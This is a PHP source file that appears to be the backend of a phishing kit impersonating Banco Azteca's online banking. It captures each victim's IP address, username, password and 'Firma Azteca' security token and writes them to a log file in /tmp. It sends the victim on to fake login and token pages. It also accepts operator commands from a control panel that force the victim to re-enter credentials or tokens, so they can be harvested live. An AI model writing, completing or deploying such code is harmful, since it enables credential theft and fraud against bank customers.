<?php
session_start();

// Capturar la IP real del cliente
$ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
if (strpos($ip_cliente, ',') !== false) {
    $ip_parts = explode(',', $ip_cliente);
    $ip_cliente = trim($ip_parts[0]);
}

$ruta = "/tmp/datos.txt";
if (!file_exists($ruta)) {
    @file_put_contents($ruta, "");
}

// 1. SI RECIBE DATOS POR FORMULARIO (POST)
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    
    // CASO A: Si viene el Token / Firma Azteca
    if (isset($_POST['token_completo'])) {
        $token = trim($_POST['token_completo']);
        $usuario = $_SESSION['usuario'] ?? 'No capturado';
        $clave = $_SESSION['clave'] ?? 'No capturada';

        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: " . $token . " | Estado: Token Recibido\n";

        @file_put_contents($ruta, $registro, FILE_APPEND);

        header("Location: espera.php");
        exit();
    } 
    
    // CASO B: Si es el formulario de Usuario y Clave inicial
    else {
        $usuario = $_POST['usr'] ?? $_POST['usuario'] ?? $_POST['user'] ?? $_POST['correo'] ?? $_POST['username'] ?? 'Usuario Web';
        $clave = $_POST['pwd'] ?? $_POST['clave'] ?? $_POST['pass'] ?? $_POST['password'] ?? '********';

        // Guardar en sesión de forma segura
        $_SESSION['usuario'] = $usuario;
        $_SESSION['clave'] = $clave;
        $_SESSION['ip'] = $ip_cliente;

        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: Pendiente | Estado: Pendiente Token\n";

        @file_put_contents($ruta, $registro, FILE_APPEND);

        header("Location: acces.php");
        exit();
    }
}

// 2. SI EL PANEL ENVÍA ORDENES POR LA URL (GET)
if (isset($_GET['accion'])) {
    $accion = $_GET['accion'];

    // Si el panel hace clic en "Solicitar Token"
    if ($accion === 'token_invalido') {
        @file_put_contents("/tmp/estado_token.txt", "invalido");
        header("Location: acces.php?error=vencido");
        exit();
    }
    
    // Si el panel hace clic en "Reintentar User"
    if ($accion === 'login_invalido' || $accion === 'reintentar_login') {
        @file_put_contents("/tmp/estado_login.txt", "invalido");
        header("Location: index.php?error=datos_incorrectos");
        exit();
    }
    
    // Si el panel ordena reintentar la Firma Azteca
    if ($accion === 'reintentar_token') {
        header("Location: acces.php?error=vencido");
        exit();
    }
}
?>
